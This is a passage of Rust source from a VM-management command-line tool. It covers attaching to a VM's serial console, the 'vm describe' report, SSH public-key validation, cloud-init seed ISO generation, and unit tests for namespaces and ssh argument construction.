        // user presses Ctrl+D we regain control and can confirm the return —
        // virsh handles the raw tty and the escape key itself.
        //
        // BUG FIXED HERE, found live on a real host: without `--force`, a console
        // left behind by a crashed/killed `delonix vm console` (SSH drop, Ctrl-C
        // hitting virsh's foreground process, terminal closed) makes libvirt
        // believe a session is still attached, and every subsequent `vm console`
        // fails with "Active console session exists for this domain" — no way
        // out short of a host-level libvirtd restart. `delonix vm console <name>`
        // is a single-operator "get me back into this VM" command, so a stale
        // lock on your own VM is the overwhelmingly common case, not a real
        // concurrent viewer to protect; `--force` (built for exactly this) takes
        // over the stale session instead of refusing forever.
        let uri = delonix_vm::libvirt_uri(name);
        // A serial console is a pty, and a pty keeps NO history: everything the
        // guest printed before you attached — the boot log, the `login:` prompt —
        // is already gone. Attaching to a VM that finished booting therefore
        // lands on a BLANK screen, and a blank screen reads as "the console is
        // broken".
        //
        // BUG FIXED HERE, reproduced on a Proxmox VE guest: `vm console pve`
        // showed nothing but the two virsh banners, while a VNC screenshot of
        // the same VM showed a healthy `pve login:`. Nothing was broken — the
        // getty had said its piece a minute earlier and had no reason to speak
        // again. One newline makes it repaint the prompt, which is the whole
        // difference between "doesn't enter the VM" and a login. It is sent
        // slightly LATE on purpose: virsh has to own the pty first, or the
        // answer is written into a pty nobody is reading yet.
        if let Some(pty) = console_pty(&uri, name) {
            std::thread::spawn(move || {
                std::thread::sleep(std::time::Duration::from_millis(600));
                nudge_serial(&pty);
            });
        }
        let status = std::process::Command::new("virsh")
            // `-e` is a GLOBAL virsh option, not a `console` one — it has to come
            // before the subcommand or virsh takes it as the domain's.
            .args([
                "-c", &uri, "-e", &esc.spec, "console", "--force", "--", name,
            ])
            .status()
            .map_err(|e| Error::Runtime {
                context: "virsh console",
                message: e.to_string(),
            })?;
        // virsh returns non-zero on some disconnects; that is not an error to
        // surface — the user asked to leave.
        let _ = status;
        eprintln!("{}", super::po::t("Back to the host shell."));
        return Ok(());
    }
    // Cloud Hypervisor: ponte tty<->socket.
    let sock = delonix_vm::console_socket(&vmdir, bare);
    if !sock.exists() {
        // The VM is alive but was started by an old binary (serial to a file,
        // not a socket). An idempotent `create` won't restart it; you have to
        // stop it and let `create` restart it with the socket.
        return Err(Error::Invalid(super::po::tf(
            "no console socket for VM '{name}' — it was started by an older delonix; run `delonix vm stop {name} && delonix vm create {name}` to restart it with a console",
            &[("name", name)],
        )));
    }
    let r = console_bridge(&sock, esc.byte);
    eprintln!("{}", super::po::t("Back to the host shell."));
    r
}

/// The key that detaches a console: the byte a terminal really sends, the
/// spelling `virsh -e` wants, and the letter to print to a human.
pub(crate) struct Escape {
    pub byte: u8,
    pub spec: String,
    pub letter: char,
}

/// Which key detaches the console: `--escape`, then `$DELONIX_CONSOLE_ESCAPE`,
/// then `^D`.
///
/// The default is `^D`: the key everybody already presses to leave a shell.
/// It used to be `^]` (telnet, virsh), but that is NOT typeable on every
/// keyboard — on a Portuguese layout `]` is `AltGr+9` and `Ctrl+AltGr+9` does
/// not produce 0x1d — and, worse, `Ctrl+D` did nothing useful: the golden
/// image auto-logs-in on ttyS0, so the guest's own EOF just restarted the
/// session. Now `Ctrl+D` detaches, the VM keeps running, and the trade-off is
/// that the guest never receives a `^D` from this console. `-e`/the env var
/// pick another key (`^]` included) for anyone who needs it.
fn resolve_escape(flag: Option<&str>) -> Result<Escape> {
    let raw = flag
        .map(str::to_string)
        .or_else(|| std::env::var("DELONIX_CONSOLE_ESCAPE").ok())
        .unwrap_or_else(|| "^D".to_string());
    let byte = escape_byte(&raw).ok_or_else(|| {
        Error::Invalid(super::po::tf(
            "invalid console escape '{raw}' — give ONE control key, as `^X` (or `X`)",
            &[("raw", &raw)],
        ))
    })?;
    // Back to the printable letter from the control byte, so what is announced
    // is what the user must press whichever of the two forms they wrote.
    let letter = (byte | 0x40) as char;
    Ok(Escape {
        byte,
        spec: format!("^{letter}"),
        letter,
    })
}

/// `^X`/`X` -> the control byte (`Ctrl` clears the top three bits). `None` for
/// anything that is not one control key, `^@` included: that byte is NUL, which
/// no terminal sends for a keypress, and accepting it would silently install an
/// escape that can never fire.
pub(crate) fn escape_byte(spec: &str) -> Option<u8> {
    let s = spec.trim();
    let c = match (s.len(), s.starts_with('^')) {
        (1, false) => s.chars().next()?,
        (2, true) => s.chars().nth(1)?,
        _ => return None,
    };
    if !c.is_ascii() {
        return None;
    }
    let b = (c.to_ascii_uppercase() as u8) & 0x1f;
    (b != 0).then_some(b)
}

/// The host pty libvirt wired the domain's serial port to (`/dev/pts/N`).
/// `virsh ttyconsole` answers this directly, so there is no XML to parse.
/// `None` when libvirt cannot say — the console still opens, it just does not
/// get the nudge below.
fn console_pty(uri: &str, name: &str) -> Option<std::path::PathBuf> {
    let out = std::process::Command::new("virsh")
        .args(["-c", uri, "ttyconsole", "--", name])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let p = String::from_utf8_lossy(&out.stdout).trim().to_string();
    (!p.is_empty()).then(|| std::path::PathBuf::from(p))
}

/// Sends one carriage return to a serial console, to make whatever is listening
/// on the other end (a getty, a shell) repaint its prompt for a viewer who
/// arrived after it was printed. Harmless in both cases: at a `login:` it
/// re-prompts, at a shell it runs an empty command.
///
/// Best-effort by design — a console that cannot be nudged is still a console,
/// so every failure here is silent rather than turned into an error the user
/// can do nothing about.
fn nudge_serial(pty: &std::path::Path) {
    use std::io::Write;
    if let Ok(mut f) = std::fs::OpenOptions::new().write(true).open(pty) {
        let _ = f.write_all(b"\r");
        let _ = f.flush();
    }
}

/// Saves stdin's tty mode and restores it on `Drop` (even on Ctrl-C, panic,
/// or VM exit) — without this the terminal would stay in raw after exiting.
struct RawTty(libc::termios);
impl RawTty {
    fn enable() -> Option<Self> {
        // SAFETY: tcgetattr/tcsetattr on fd 0 (stdin); no preconditions.
        unsafe {
            if libc::isatty(0) != 1 {
                return None;
            }
            let mut t: libc::termios = std::mem::zeroed();
            if libc::tcgetattr(0, &mut t) != 0 {
                return None;
            }
            let orig = t;
            libc::cfmakeraw(&mut t);
            libc::tcsetattr(0, libc::TCSANOW, &t);
            Some(RawTty(orig))
        }
    }
}
impl Drop for RawTty {
    fn drop(&mut self) {
        // SAFETY: restores the saved original termios.
        unsafe {
            libc::tcsetattr(0, libc::TCSANOW, &self.0);
        }
    }
}

/// Connects stdin/stdout to the console socket, byte by byte, until `Ctrl-D`
/// (0x1d) on stdin — the same escape key as `telnet`.
fn console_bridge(sock: &std::path::Path, escape: u8) -> Result<()> {
    use std::io::{Read, Write};
    use std::os::unix::net::UnixStream;
    let stream = UnixStream::connect(sock).map_err(|e| Error::Runtime {
        context: "vm console",
        message: e.to_string(),
    })?;
    use std::os::unix::io::AsRawFd;
    let _raw = RawTty::enable();
    eprintln!("[connected — the console returns here when you detach or the VM powers off]\r");

    // Bidirectional bridge with `poll()` on a single thread: reacts to stdin AND
    // to the socket, and — the point of the fix — RETURNS to the host when the
    // socket closes (the VM powered off/shut down), without getting stuck in a
    // stdin `read`. The escape key (Ctrl-D by default) detaches; `exit` inside the VM goes to the
    // getty (autologin), not here — so the escape key is announced.
    let mut wr = stream.try_clone().map_err(|e| Error::Runtime {
        context: "vm console",
        message: e.to_string(),
    })?;
    let mut rd = stream;
    // Same reason as the libvirt path (see `nudge_serial`): the pty/socket has
    // no history, so a viewer who attaches after the boot finished sees nothing
    // until the getty is given a reason to reprint its prompt.
    let _ = wr.write_all(b"\r");
    let _ = wr.flush();
    let (in_fd, sock_fd) = (std::io::stdin().as_raw_fd(), rd.as_raw_fd());
    let mut buf = [0u8; 4096];
    'bridge: loop {
        let mut fds = [
            libc::pollfd {
                fd: in_fd,
                events: libc::POLLIN,
                revents: 0,
            },
            libc::pollfd {
                fd: sock_fd,
                events: libc::POLLIN,
                revents: 0,
            },
        ];
        // SAFETY: poll over 2 valid pollfds; -1 = blocks until an event.
        if unsafe { libc::poll(fds.as_mut_ptr(), 2, -1) } < 0 {
            break;
        }
        // stdin -> socket (Ctrl-D detaches; host EOF exits).
        if fds[0].revents & (libc::POLLIN | libc::POLLHUP) != 0 {
            match std::io::stdin().read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if buf[..n].contains(&escape) {
                        break;
                    }
                    if wr.write_all(&buf[..n]).is_err() {
                        break;
                    }
                }
            }
        }
        // socket -> stdout; EOF = the VM closed → returns to the host.
        if fds[1].revents & (libc::POLLIN | libc::POLLHUP) != 0 {
            match rd.read(&mut buf) {
                Ok(0) | Err(_) => break 'bridge,
                Ok(n) => {
                    let mut out = std::io::stdout();
                    if out.write_all(&buf[..n]).is_err() || out.flush().is_err() {
                        break;
                    }
                }
            }
        }
    }
    let _ = wr.shutdown(std::net::Shutdown::Both);
    eprintln!("\r\n[console closed]\r");
    Ok(())
}

pub(crate) fn cmd_describe(base: &std::path::Path, names: &[String]) -> Result<()> {
    for (i, name) in names.iter().enumerate() {
        let vm = delonix_vm::status(base, name)?;
        if i > 0 {
            println!();
        }
        // The guest's own answer (`vm.guest-agent`) is asked only of a running
        // VM, and a failure to ask is shown in its block, never fatal: the
        // rest of the description is the engine's record and stands on its own.
        let guest = delonix_vm::guest_info(base, name);
        describe_one(&vm, &guest);
    }
    Ok(())
}

/// `vm rm`'s old body — now also the target of the generic `delete vm`.
pub(crate) fn cmd_rm(base: &std::path::Path, name: &str, force: bool) -> Result<()> {
    let res = if force {
        delonix_vm::remove_force(base, name)
    } else {
        delonix_vm::remove(base, name)
    };
    if let Err(e) = res {
        // Backend cleanup refused: the local record was kept intact on
        // purpose (no orphan VMs in libvirt) — tell the user how to
        // force it, instead of leaving them in a dead end.
        if !force && e.number() != 4501 {
            output::warn(&super::po::tf(
                "the VM record was kept; `delonix delete vm {name} --force` discards it anyway",
                &[("name", name)],
            ));
        }
        return Err(e.into());
    }
    println!("{name}");
    Ok(())
}

/// Size of a file on disk, if readable. An overlay/disk that disappeared
/// (deleted by hand) gives `None` and the field omits the size — better than
/// printing `0 B`, which would read as "empty" instead of "doesn't exist".
fn file_size(path: &str) -> Option<u64> {
    std::fs::metadata(path).ok().map(|m| m.len())
}

/// Says, on stderr, that a VM was created WITHOUT the anti-spoofing filter
/// (ADR-0055). Reads the RECORD, not the request, so it speaks for what was
/// actually persisted — the same thing `vm start` will rebuild.
/// Says on stderr, and writes to the event log, every anti-spoofing grant a
/// VM's tap is running with — at create, apply, start and restart, the moments
/// the grant is put on the wire. The node policy granted it; the log is how
/// the owner sees it was used (ADR-0121 D3, the container's own contract).
fn announce_source_grants(base: &std::path::Path, vm: &delonix_compute::Vm) {
    if vm.boot.allow_mac_spoofing {
        if vm.backend == "cloud-hypervisor" {
            output::warn(&super::po::tf(
                "vm/{name}: the engine network's MAC pin is OFF (--allow-mac-spoofing) — this guest may send frames with any source MAC; its source address is still checked",
                &[("name", &vm.name)],
            ));
        } else {
            output::warn(&super::po::tf(
                "vm/{name}: anti-spoofing is OFF (--allow-mac-spoofing) — this guest may send frames with any source MAC and answer ARP for any address on its L2",
                &[("name", &vm.name)],
            ));
        }
        delonix_node::events::emit(
            base,
            "vm",
            "source-mac-pin-off",
            &vm.name,
            &vm.name,
            Some(&vm.backend),
        );
    }
    if !vm.boot.allowed_source_prefixes.is_empty() {
        let list = vm.boot.allowed_source_prefixes.join(",");
        output::warn(&super::po::tf(
            "vm/{name}: may also send from {prefixes} (--allow-source)",
            &[("name", &vm.name), ("prefixes", &list)],
        ));
        delonix_node::events::emit(
            base,
            "vm",
            "source-prefixes-allowed",
            &vm.name,
            &vm.name,
            Some(&list),
        );
    }
}

/// The `Antispoof` line of `vm describe`. **Pure.** `None` where no filter
/// applies (a backend with neither, or a libvirt user-mode NIC without a tap),
/// so the line is not a claim about a control that is not there.
fn antispoof_describe(vm: &delonix_compute::Vm) -> Option<String> {
    if vm.backend == "cloud-hypervisor" {
        // ADR-0121: the engine network's `dlxspoof` pin.
        return Some(if vm.boot.allow_mac_spoofing {
            super::po::t(
                "OFF for the MAC — allowMacSpoofing (the source address is still checked; ADR-0121)",
            )
            .to_string()
        } else {
            super::po::t("on (engine network: MAC + source address)").to_string()
        });
    }
    if vm.backend != "libvirt" || !matches!(vm.tap.as_str(), "nat" | "network" | "bridge") {
        return None;
    }
    Some(if vm.boot.allow_mac_spoofing {
        super::po::t("OFF — allowMacSpoofing (any source MAC; ADR-0055)").to_string()
    } else {
        super::po::t("on (delonix-antispoof: MAC + ARP)").to_string()
    })
}

/// The `Allowed sources` line of `vm describe`: the source prefixes the node
/// policy granted the VM's tap (ADR-0121 D2). **Pure.** `None` when none.
fn allowed_sources_describe(vm: &delonix_compute::Vm) -> Option<String> {
    (!vm.boot.allowed_source_prefixes.is_empty())
        .then(|| vm.boot.allowed_source_prefixes.join(", "))
}

/// The `Network` line of `vm describe`: where the VM IS, not what it was
/// asked for. For libvirt that is the libvirt network or host bridge its domain
/// names, said as such, because `default` alone would read as the engine's
/// default network. **Pure.**
fn describe_network(vm: &delonix_compute::Vm) -> String {
    let Some(net) = delonix_compute::vm::attached_network(vm) else {
        return super::po::t("<none> (user-mode NIC: egress only)").to_string();
    };
    if vm.backend != "libvirt" || vm.boot.libvirt_xml.is_some() {
        return net;
    }
    if vm.tap == "bridge" {
        super::po::tf("{name} (host bridge)", &[("name", &net)])
    } else {
        super::po::tf("{name} (libvirt network)", &[("name", &net)])
    }
}

fn describe_one(
    vm: &delonix_compute::Vm,
    guest: &delonix_vm::Result<Option<delonix_vm::GuestInfo>>,
) {
    let mut d = output::Describe::new();
    d.field("Name", &vm.name);
    d.field("Status", vm_status_word(vm));
    d.field("Backend", &vm.backend);
    d.field("Created", output::fmt_local(vm.created_unix));
    d.field("Age", output::fmt_age(vm.created_unix));
    // As `container describe` prints them: without this a label on a VM — the
    // stack that owns it included — was visible nowhere.
    if vm.labels.is_empty() {
        d.field("Labels", "<none>");
    } else {
        d.section("Labels");
        for (k, v) in &vm.labels {
            d.item(format!("{k}={v}"));
        }
    }
    d.field(
        "PID",
        vm.pid
            .map(|p| p.to_string())
            .unwrap_or_else(|| "<none>".into()),
    );
    d.field(
        "Restart policy",
        vm.restart_policy.as_deref().unwrap_or("no"),
    );

    // ADR-0048 D4: where the login comes from, never the value (that is
    // `vm ls --credentials --reveal`).
    let images = super::vmimage::VmImageStore::open(state_root()).ok();
    let cred = credentials_of(vm, images.as_ref(), false);
    if cred.source != "none" {
        let (user, password) = cred.cells();
        d.section("Credentials");
        d.sub("User", user);
        d.sub("Password", password);
        d.sub("Source", cred.source);
        d.sub_opt("Note", cred.note.as_deref());
    }

    d.section("Resources");
    d.sub("vCPUs", vm.vcpus.to_string());
    d.sub("Memory", &vm.memory);

    d.section("Disk");
    d.sub("Base", &vm.disk);
    d.sub("Overlay", &vm.overlay);
    // REAL on-disk size of the overlay (what the VM wrote on top of the base).
    d.sub_opt("Overlay size", file_size(&vm.overlay).map(output::fmt_size));
    // WHERE the base came from, for a VM `delonix appliance` booted: the
    // product and the exact build, as the record kept it (ADR-0144 D1). The
    // base path above names the store entry, which a re-pull can rewrite; the
    // digest is the immutable name of the build this VM actually booted.
    d.sub_opt(
        "Appliance",
        vm.annotations
            .get(super::appliance::ANNOTATION)
            .map(String::as_str),
    );

    d.section(k::NETWORK);
    d.sub(k::NETWORK, describe_network(vm));
    // An isolation boundary that is invisible is an isolation boundary nobody
    // audits — shown always, `default` included, so "which namespace is this VM
    // in" never needs a guess or a look at the JSON.
    d.sub("Namespace", &vm.namespace);
    d.sub("IP", vm.ip.as_deref().unwrap_or("<none>"));
    let svc = super::svc::SvcIndex::load().rows(&vm.name, &vm.namespace, vm.ip.as_deref());
    if !svc.is_empty() {
        d.sub("Services", super::svc::cell(&svc));
    }
    d.sub("TAP", if vm.tap.is_empty() { "<none>" } else { &vm.tap });
    d.sub("MAC", &vm.mac);
    d.sub_opt("Antispoof", antispoof_describe(vm));
    d.sub_opt("Allowed sources", allowed_sources_describe(vm));
    d.sub_opt(
        "Published",
        super::vm_publish::shown(&vm.boot.published_ports),
    );
    // A change recorded while the VM ran (ADR-0130 D1): shown as pending until
    // the VM boots with it. `none` when the change removes every port.
    d.sub_opt(
        "Published (next boot)",
        vm.pending_published_ports.as_deref().map(|p| {
            super::vm_publish::shown(p).unwrap_or_else(|| super::po::t("none").to_string())
        }),
    );

    if vm.status == delonix_model::records::Status::Running {
        d.section("Guest");
        match guest {
            Ok(Some(g)) => {
                d.sub("OS", g.os.as_deref().unwrap_or("<not reported>"));
                d.sub_opt("Kernel", g.kernel.as_deref());
                d.sub_opt("Hostname", g.hostname.as_deref());
                d.sub(
                    "Agent",
                    g.agent_version
                        .as_deref()
                        .map(|v| format!("qemu-guest-agent {v}"))
                        .unwrap_or_else(|| "answering".into()),
                );
                for f in &g.filesystems {
                    let size = match (f.used_bytes, f.total_bytes) {
                        (Some(u), Some(t)) => {
                            format!(" {} / {}", output::fmt_size(u), output::fmt_size(t))
                        }
                        _ => String::new(),
                    };
                    d.sub(
                        "Filesystem",
                        format!("{} ({}){size}", f.mountpoint, f.fstype),
                    );
                }
            }
            Ok(None) => {
                d.sub("Agent", "<none> — this backend or guest runs no agent");
            }
            Err(e) => {
                d.sub("Agent", format!("<unavailable> — {e}"));
            }
        }
    }

    d.field("API socket", &vm.api_socket);
    d.print();
}

// ---------------------------------------------------------------------------
// Per-instance NoCloud cloud-init ISO generation (not to be confused with the
// golden image build, in `cmd::vmimage` — this runs once per VM, at startup;
// that one runs once per image, at build time).
// ---------------------------------------------------------------------------

/// Resolve a `--ssh-key` entry: literal, or `@path` to read from a file.
pub(crate) fn resolve_ssh_key(spec: &str) -> Result<String> {
    let key = read_ssh_key(spec)?;
    check_public_keys(&key)?;
    Ok(key)
}

/// Every line of `text` is a public key, as `authorized_keys` takes them (options
/// may come first). Anything else booted a VM nobody could log in to (#1767).
fn check_public_keys(text: &str) -> Result<()> {
    let is_key = |line: &str| {
        let words: Vec<&str> = line.split_whitespace().collect();
        words.windows(2).any(|w| {
            ["ssh-", "ecdsa-sha2-", "sk-ssh-", "sk-ecdsa-"]
                .iter()
                .any(|t| w[0].starts_with(t))
                && w[1].starts_with("AAAA")
        })
    };
    let mut lines = text
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .peekable();
    if lines.peek().is_some() && lines.all(is_key) {
        return Ok(());
    }
    Err(Error::Invalid(
        super::po::t(
            "--ssh-key is not a public key: give `ssh-ed25519 AAAA…`, or `@file` with the `.pub` file",
        )
        .to_string(),
    ))
}

fn read_ssh_key(spec: &str) -> Result<String> {
    match spec.strip_prefix('@') {
        Some(path) => std::fs::read_to_string(path)
            .map(|s| s.trim().to_string())
            .map_err(|e| {
                Error::Invalid(format!(
                    "{} '{path}': {e}",
                    super::po::t("could not read the SSH key from")
                ))
            }),
        None => Ok(spec.trim().to_string()),
    }
}

/// Packages a caller-supplied `user-data` document into a NoCloud seed ISO.
///
/// The BUILDERS moved to `delonix_vm::cloudinit` — this is now the thin part
/// that stays in the CLI, and the split is the point: hostname/user/keys are
/// INTENT and belong in `VmConfig`, where every backend can realize them its own
/// way; a `--user-data` document is a file on this host, so it can only ever be
/// a seed. Keeping a second copy of the generator here is what made cloud-init
/// local-only in the first place.
///
/// `pub(crate)` because `cmd::vmfile` still packages an author's own document.
#[allow(clippy::too_many_arguments)] // the seed's fields, one to one
pub(crate) fn generate_seed_iso(
    namespace: &str,
    vm_name: &str,
    hostname: Option<&str>,
    ssh_keys: &[String],
    user_data_override: Option<&std::path::Path>,
    volumes: &[delonix_vm::VmVolume],
    fs: delonix_vm::cloudinit::SeedFs,
    network: &str,
) -> Result<PathBuf> {
    let mac = delonix_compute::vm_registry::guest_mac(
        &delonix_compute::vm::scoped_vm_name(namespace, vm_name),
        network,
    )?;
    // The user's own user-data replaces EVERYTHING — there is nowhere to inject
    // the volume mounts without merging them. Warn instead of losing them
    // silently (the `<filesystem>` stays in the XML, but the guest will not
    // mount them by itself without a `mounts:` entry). Stays HERE and not in the
    // engine: it is about a flag the CLI accepted.
    if user_data_override.is_some() && !volumes.is_empty() {
        eprintln!(
            "{}",
            super::po::tf(
                "WARNING: VM '{vm_name}': custom --user-data/seed does not include the 9p volume mounts — add them manually (tags: {tags})",
                &[
                    ("vm_name", vm_name),
                    (
                        "tags",
                        &volumes.iter().map(|v| v.tag.as_str()).collect::<Vec<_>>().join(", "),
                    ),
                ],
            )
        );
    }
    let resolved: Result<Vec<String>> = ssh_keys.iter().map(|s| resolve_ssh_key(s)).collect();
    Ok(delonix_vm::cloudinit::generate_seed(
        &state_root(),
        namespace,
        vm_name,
        hostname,
        None,
        &resolved?,
        user_data_override,
        volumes,
        fs,
        &mac,
    )?)
}

/// Handles the `init` of this group (see `cmd::scaffold`).
/// The generator behind `vm init`, exposed so `delonix init` can dispatch here once it has
/// DETECTED a VM project (a `VMfile`) instead of duplicating it.
#[allow(clippy::too_many_arguments)] // mirrors the `StackCmd::Init`/`VmCmd::Init` clap variant 1:1
pub(crate) fn init_for(
    target: super::scaffold::Target,
    dir: PathBuf,
    name: Option<String>,
    image: Option<String>,
    force: bool,
    template: Option<String>,
    template_version: Option<String>,
    up: bool,
) -> Result<()> {
    let name = name.unwrap_or_else(|| {
        // Without `--name`, use the DIRECTORY name. Can't use `canonicalize`: the
        // directory doesn't exist yet (it's `init` that creates it) and would
        // always fail, falling into the fallback — every project got named "app".
        // `.`/empty resolve to the cwd; a new path uses its basename.
        let p = if dir.as_os_str().is_empty() || dir == std::path::Path::new(".") {
            std::env::current_dir().ok()
        } else {
            Some(dir.clone())
        };
        p.as_deref()
            .and_then(|p| p.file_name())
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_else(|| "app".to_string())
    });
    super::scaffold::init(
        target,
        &super::scaffold::InitOpts {
            dir,
            name,
            image,
            force,
            template,
            template_version,
            up,
            edge: Default::default(),
        },
    )
}

#[cfg(test)]
mod tests {
    /// ADR-0086 D7 (reverting ADR-0069 #2): the same VM name in two namespaces
    /// is NO LONGER a conflict — each namespace keys its own `vms/<ns>/` subtree,
    /// so `apply` matches a record by `(namespace, name)`. `vm_ns` normalizes an
    /// empty namespace (a record written before the field existed) to `default`,
    /// so matching stays correct across record generations.
    #[test]
    fn a_vm_key_has_to_be_a_public_key() {
        for good in [
            "ssh-ed25519 AAAAC3 me@host",
            "sk-ssh-ed25519@openssh.com AAAAG",
            "from=\"10.0.0.0/8\" ssh-rsa AAAAB3",
            "# mine\nssh-ed25519 AAAA1\necdsa-sha2-nistp256 AAAA2\n",
        ] {
            assert!(super::resolve_ssh_key(good).is_ok(), "{good}");
        }
        for bad in [
            "garbage",
            "",
            "ssh-ed25519",
            "-----BEGIN OPENSSH PRIVATE KEY-----",
        ] {
            assert!(super::resolve_ssh_key(bad).is_err(), "must refuse {bad:?}");
        }
    }

    #[test]
    fn reach_prints_an_address_a_vm_can_type() {
        let any = |gw, ip| super::reach_address("0.0.0.0", gw, ip, "18102", "80");
        assert_eq!(
            any(Some("192.168.122.1"), Some("10.200.0.2")),
            "192.168.122.1:18102"
        );
        assert_eq!(any(None, Some("10.200.0.2")), "10.200.0.2:80");
        assert_eq!(any(None, None), "<address of this host>:18102");
        assert_eq!(
            super::reach_address("10.1.1.1", None, None, "81", "80"),
            "10.1.1.1:81"
        );
    }

    #[test]
    fn vm_ns_normalizes_empty_to_default() {
        let mk = |ns: &str| {
            let mut v: delonix_compute::Vm = serde_json::from_value(serde_json::json!({
                "name": "web", "disk": "/d", "overlay": "/o", "vcpus": 1,
                "memory": "64M", "network": "", "tap": "", "mac": "",
                "api_socket": "", "status": "Stopped", "created_unix": 0,
                "backend": "cloud-hypervisor"
            }))
            .unwrap();
            v.namespace = ns.to_string();
            v
        };
        assert_eq!(super::vm_ns(&mk("")), "default");
        assert_eq!(super::vm_ns(&mk("default")), "default");
        assert_eq!(super::vm_ns(&mk("prod")), "prod");
        // Two `web` in different namespaces are distinct records (different ns).
        assert_ne!(super::vm_ns(&mk("prod")), super::vm_ns(&mk("staging")));
    }

    /// Two VMs called `web`, one per namespace, are two resources of a plan
    /// (ADR-0086 D7). The plan used to know both as `web`: it compared the
    /// document of one with the record of the other, and the ownership stamp
    /// for `prod/web` was written on the `web` of `default`.
    #[test]
    fn a_stack_tells_a_vm_from_its_homonym_in_another_namespace() {
        let tmp = tempfile::tempdir().unwrap();
        for ns in ["default", "prod"] {
            let vm: delonix_compute::Vm = serde_json::from_value(serde_json::json!({
                "name": "web", "namespace": ns, "disk": format!("/{ns}"), "overlay": "/o",
                "vcpus": 1, "memory": "64M", "network": "", "tap": "", "mac": "",
                "api_socket": "", "status": "Stopped", "created_unix": 0,
                "backend": "cloud-hypervisor"
            }))
            .unwrap();
            let reference = super::vm_ref(&vm);
            let (st, key) = super::record_store(tmp.path(), &reference).unwrap();
            assert_eq!(key, "web");
            st.save(key, &vm).unwrap();
        }
        let doc = crate::cmd::manifest::load_str(
            "apiVersion: delonix.io/v1\nkind: VirtualMachine\nmetadata: { name: web, namespace: prod }\nspec: { disk: /prod }\n",
            "t",
        )
        .unwrap();
        let reference = crate::cmd::manifest::plan_name(&doc[0]);
        assert_eq!(reference, "prod/web");

        let created = [("command".to_string(), "x".to_string())].into();
        super::stamp_in(
            tmp.path(),
            &reference,
            "s",
            &Default::default(),
            Some(&created),
            false,
        )
        .unwrap();

        let mut seen: Vec<_> = super::actual_in(tmp.path())
            .unwrap()
            .into_iter()
            .map(|a| (a.name, a.fields["disk"].clone(), a.owner))
            .collect();
        seen.sort();
        assert_eq!(
            seen,
            [
                (
                    "prod/web".to_string(),
                    "/prod".to_string(),
                    Some("s".to_string())
                ),
                ("web".to_string(), "/default".to_string(), None),
            ],
            "the stack that applied `prod/web` owns that VM, and only that one"
        );
        let specs = super::created_specs_in(tmp.path()).unwrap();
        assert_eq!(specs.keys().collect::<Vec<_>>(), ["prod/web"]);
    }

    #[test]
    fn ssh_argv_without_a_wrap_is_plain_ssh() {
        let argv = super::ssh_argv(None, &[], "delonix", "10.0.2.5", &[]);
        assert_eq!(argv[0], "ssh");
        let dd = argv.iter().position(|a| a == "--").expect("no --");
        assert_eq!(argv[dd + 1], "delonix@10.0.2.5");
    }

    /// The bug found auditing VMaaS readiness: a Cloud Hypervisor VM's tap
    /// lives inside the holder's OWN netns, and a plain `ssh` run from this
    /// process never had a route there — it reported "No route to host"
    /// even though the engine's own ARP probe (run FROM INSIDE the holder)
    /// had just confirmed the VM was up. The wrap has to land IN FRONT of
    /// `ssh`, whole, with nothing of `ssh`'s own argv disturbed.
    #[test]
    fn ssh_argv_puts_the_holder_netns_wrap_in_front_of_ssh_unchanged() {
        let wrap = [
            "nsenter".to_string(),
            "-t".to_string(),
            "4242".to_string(),
            "-U".to_string(),
            "-m".to_string(),
            "-n".to_string(),
            "--preserve-credentials".to_string(),
            "--".to_string(),
        ];
        let plain = super::ssh_argv(None, &[], "delonix", "10.200.1.9", &[]);
        let wrapped = super::ssh_argv(Some(&wrap), &[], "delonix", "10.200.1.9", &[]);
        assert_eq!(wrapped[0], "nsenter");
        assert_eq!(&wrapped[..wrap.len()], &wrap[..]);
        // After the wrap's own `--` comes `ssh`, told to read no configuration
        // file (#1765), and then the unwrapped case, byte for byte.
        assert_eq!(&wrapped[wrap.len()..wrap.len() + 3], ["ssh", "-F", "none"]);
        assert_eq!(&wrapped[wrap.len() + 3..], &plain[1..]);
        assert!(!plain.contains(&"-F".to_string()));
    }

    #[test]
    fn ssh_argv_carries_the_identity_and_the_trailing_command() {
        let argv = super::ssh_argv(
            None,
            &[std::path::PathBuf::from("/home/x/key")],
            "root",
            "10.0.2.5",
            &["hostname".to_string()],
        );
        let i = argv.iter().position(|a| a == "-i").expect("no -i");
        assert_eq!(argv[i + 1], "/home/x/key");
        assert_eq!(argv.last().unwrap(), "hostname");
    }

    /// Several identities each get their own `-i`, in order, before `--`.
    #[test]
    fn ssh_argv_gives_each_identity_its_own_dash_i_in_order() {
        let keys = [
            std::path::PathBuf::from("/h/.ssh/id_rsa"),
            std::path::PathBuf::from("/h/.ssh/id_ed25519"),
        ];
        let argv = super::ssh_argv(None, &keys, "delonix", "10.0.2.5", &[]);
        let dd = argv.iter().position(|a| a == "--").expect("no --");
        let given: Vec<&str> = argv[..dd]
            .windows(2)
            .filter(|w| w[0] == "-i")
            .map(|w| w[1].as_str())
            .collect();
        assert_eq!(given, ["/h/.ssh/id_rsa", "/h/.ssh/id_ed25519"]);
    }

    /// The caller's default keys, found by path under THEIR home, in the order
    /// `ssh` itself tries them; a public key, a missing name or a directory is
    /// not an identity.
    #[test]
    fn default_ssh_identities_are_the_callers_existing_private_keys_in_ssh_order() {
        let tmp = tempfile::tempdir().unwrap();
        let ssh = tmp.path().join(".ssh");
        std::fs::create_dir_all(ssh.join("id_ecdsa")).unwrap(); // a directory
        std::fs::write(ssh.join("id_ed25519"), b"k").unwrap();
        std::fs::write(ssh.join("id_ed25519.pub"), b"k").unwrap();
        std::fs::write(ssh.join("id_rsa"), b"k").unwrap();
        assert_eq!(
            super::default_ssh_identities(tmp.path()),
            vec![ssh.join("id_rsa"), ssh.join("id_ed25519")]
        );
        assert!(super::default_ssh_identities(&tmp.path().join("nobody")).is_empty());
    }

    /// Runs a remote line in a real `bash`, on a `$HOME` whose `.local/bin` has
    /// a `delonix` that prints its arguments and the `systemd-run` given.
    fn run_remote_line(line: &str, systemd_run: &str) -> String {
        use std::os::unix::fs::PermissionsExt;
        let home = tempfile::tempdir().unwrap();
        let bin = home.path().join(".local/bin");
        std::fs::create_dir_all(&bin).unwrap();
        for (name, body) in [
            ("delonix", "echo \"engine: $*\""),
            ("systemd-run", systemd_run),
        ] {
            let p = bin.join(name);
